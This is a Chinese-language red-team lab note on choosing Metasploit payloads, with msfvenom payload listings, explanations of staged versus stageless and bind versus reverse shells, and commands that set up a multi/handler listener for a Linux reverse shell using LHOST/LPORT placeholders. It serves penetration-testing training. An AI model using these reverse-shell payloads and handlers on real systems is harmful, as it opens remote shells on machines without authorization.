# Payload 选择（R-MSF-05）

- 适用系统与版本：Linux；实测 Metasploit Framework 6.5.7-dev（Kali Rolling 2026.3）。
- 前提：已确认目标平台与架构（Linux/Windows、x64/x86）。
- 占位符：`<LHOST>`、`<LPORT>`。
- 证据状态：靶场实测（`work/redteam/lab-20261224/raw/run3.txt` 第 3–18、51–60、90–106 行；`run6.txt` 第 6–8 行）。

## 列出可用载荷

```bash
# 列出指定平台/架构下所有载荷及其说明
msfvenom -l payloads | grep linux/x64
```

实测输出（节选）：

```text
linux/x64/meterpreter/reverse_tcp      Inject the mettle server payload (staged). Connect back to the attacker
linux/x64/meterpreter_reverse_tcp      Run the Meterpreter / Mettle server payload (stageless)
linux/x64/shell/reverse_tcp            Spawn a command shell (staged). Connect back to the attacker
linux/x64/shell_reverse_tcp            Connect back to attacker and spawn a command shell
linux/x64/shell_bind_tcp               Listen for a connection and spawn a command shell
```

## 命名规律

- `shell_reverse_tcp` / `meterpreter_reverse_tcp`：**stageless**，单文件自带完整载荷，体积大（实测 meterpreter 会话建立时会 `Sending stage (3106788 bytes) to 127.0.0.1`，这是 Meterpreter 的 stage 交接）。
- `shell/reverse_tcp` / `meterpreter/reverse_tcp`：**staged**，先发一个小 stager 再下载 stage；小空间利用用 staged，网络受限或需要单文件用 stageless。
- `shell` 得到的是原始命令 shell（`sessions -i 1 -c "id"` 可用，但没有 Meterpreter 扩展命令）；`meterpreter` 支持 `sysinfo`/`download`/`portfwd` 等。
- `bind_tcp` 目标监听、攻击方连接；`reverse_tcp` 目标回连攻击方，需要可达的 `LHOST`。

## 与 handler 的对应关系

```bash
# handler 的 PAYLOAD 必须与生成时 -p 完全一致，否则握不上
use exploit/multi/handler
set PAYLOAD linux/x64/shell_reverse_tcp
set LHOST <LHOST>
set LPORT <LPORT>
```

实测：`exploit/multi/handler` 默认载荷是 `generic/shell_reverse_tcp`，必须先 `set PAYLOAD` 为与生成载荷相同的路径名。

## 失败输出与下一分支

- `No payload configured, defaulting to php/meterpreter/reverse_tcp`：exploit 模块未设 PAYLOAD，按目标平台显式 `set PAYLOAD`。
- 会话建立但 `sessions -l` 类型是 `shell`：使用的是普通 shell 载荷，需要 Meterpreter 功能就换 `meterpreter` 载荷。

## 对应检测观测

- Meterpreter 的 stage 传输在文件下载/内存执行侧有观测；载荷字符串检测见 [检测观测.md](../../../检测响应/终端检测机制深挖/AMSI架构与绕过/README.md)。

## 来源与许可

- 载荷清单与行为来自 Metasploit Framework 6.5.7-dev 实测；许可 BSD。
